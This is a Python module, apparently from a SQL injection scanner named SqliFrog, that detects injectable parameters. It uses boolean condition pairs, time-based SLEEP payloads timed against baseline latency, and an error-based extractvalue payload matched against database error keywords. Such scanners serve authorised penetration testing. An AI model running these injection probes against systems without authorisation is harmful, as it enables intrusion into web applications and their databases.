# SqliFrog v1.2 — detection: multi-context, baseline-noise aware,
# boolean confirmation round, time detection vs measured baseline latency.
import asyncio
import statistics
import time

from .context import contexts_for
from .injector import unpack
from .log import get_logger
from .utils import similarity


class Detector:
    def __init__(self, engine, injector, baseline_text, debug=False,
                 baseline_samples=None, baseline_status=200):
        self.engine = engine
        self.injector = injector
        self.baseline = baseline_text
        self.technique = None
        self.context = None          # InjectionContext that worked
        self.debug = debug
        self.baseline_status = baseline_status
        samples = baseline_samples or [baseline_text]
        # How much the page changes between plain loads (dynamic noise).
        sims = [similarity(samples[i], samples[j])
                for i in range(len(samples)) for j in range(i + 1, len(samples))]
        self.noise_similarity = min(sims) if sims else 1.0
        # True-condition page must resemble baseline at least this much.
        self.true_threshold = min(0.95, self.noise_similarity)

    def _dbg(self, msg):
        get_logger("sqlifrog.detector", debug=self.debug).debug(msg)

    async def _send_payload(self, param, payload, where):
        url, data, headers = unpack(self.injector.inject(param, payload, where))
        safe = {k: "***" for k in data} if isinstance(data, dict) else data
        self._dbg(f"sending: url={url} data={safe}")
        return await self.engine.request(url, data=data, headers=headers)

    def _original(self, param, where):
        getter = getattr(self.injector, "original", None)
        return getter(param, where) if getter else ""

    async def _boolean_pair(self, param, where, ctx, true_cond, false_cond):
        original = self._original(param, where)
        true_res, false_res = await asyncio.gather(
            self._send_payload(param, ctx.condition(original, true_cond), where),
            self._send_payload(param, ctx.condition(original, false_cond), where),
        )
        if not true_res[1] or not false_res[1]:
            return False
        true_sim = similarity(true_res[1], self.baseline)
        false_sim = similarity(false_res[1], self.baseline)
        tf_sim = similarity(true_res[1], false_res[1])
        self._dbg(f"[{ctx.name}] sim true={true_sim:.4f} false={false_sim:.4f} "
                  f"tf={tf_sim:.4f} threshold={self.true_threshold:.4f}")
        return (true_sim >= self.true_threshold
                and false_sim < self.true_threshold
                and tf_sim < self.true_threshold)

    async def detect_boolean(self, param: str, where: str) -> bool:
        if not self.baseline.strip():
            return False
        for ctx in contexts_for(self._original(param, where)):
            if await self._boolean_pair(param, where, ctx, "1=1", "1=2"):
                # Confirm with a different condition pair before believing it.
                if await self._boolean_pair(param, where, ctx, "2>1", "2<1"):
                    self.technique, self.context = "boolean", ctx
                    return True
                self._dbg(f"[{ctx.name}] first pair matched, confirmation failed")
        return False

    async def _timed(self, param, where, payload):
        t0 = time.monotonic()
        await self._send_payload(param, payload, where)
        return time.monotonic() - t0

    async def detect_time(self, param: str, where: str, sleep_sec: int = 3) -> bool:
        if not self.baseline:
            return False
        original = self._original(param, where)
        # Baseline latency: plain original value, twice, median.
        base_times = [await self._timed(param, where, original) for _ in range(2)]
        base = statistics.median(base_times)
        self._dbg(f"baseline latency median={base:.2f}s")
        for ctx in contexts_for(original):
            payload = ctx.condition(original, f"SLEEP({sleep_sec})")
            times = [await self._timed(param, where, payload) for _ in range(2)]
            med = statistics.median(times)
            self._dbg(f"[{ctx.name}] sleep latency median={med:.2f}s")
            if med > base + sleep_sec - 0.5:
                self.technique, self.context = "time", ctx
                return True
            # A context that does not sleep at all will not start sleeping;
            # but a syntax error is fast too, so keep trying other contexts
            # only while responses stay near baseline speed.
            if med > base + 1.0:
                break
        return False

    async def detect_error(self, param: str, where: str) -> bool:
        if not self.baseline:
            return False
        original = self._original(param, where)
        base_low = self.baseline.lower()
        keywords = ["xpatherror", "sql syntax", "odbc", "sqlite", "postgres", "mysql"]
        for ctx in contexts_for(original):
            payload = ctx.condition(
                original, "extractvalue(1,concat(0x7e,(SELECT 1)))")
            status, text, _ = await self._send_payload(param, payload, where)
            if not text:
                continue
            low = text.lower()
            if any(k in low and k not in base_low for k in keywords):
                self.technique, self.context = "error", ctx
                return True
        return False

    async def run(self, param: str, where: str, technique: str = "all") -> bool:
        if not self.baseline or len(self.baseline.strip()) == 0:
            return False
        plan = {
            "all": ["boolean", "error", "time"],
            "union": ["boolean", "error"],
            "blind": ["boolean", "time"],
            "boolean": ["boolean"],
            "error": ["error"],
            "time": ["time"],
        }.get((technique or "all").lower(), ["boolean", "error", "time"])
        for step in plan:
            if await getattr(self, f"detect_{step}")(param, where):
                return True
        return False
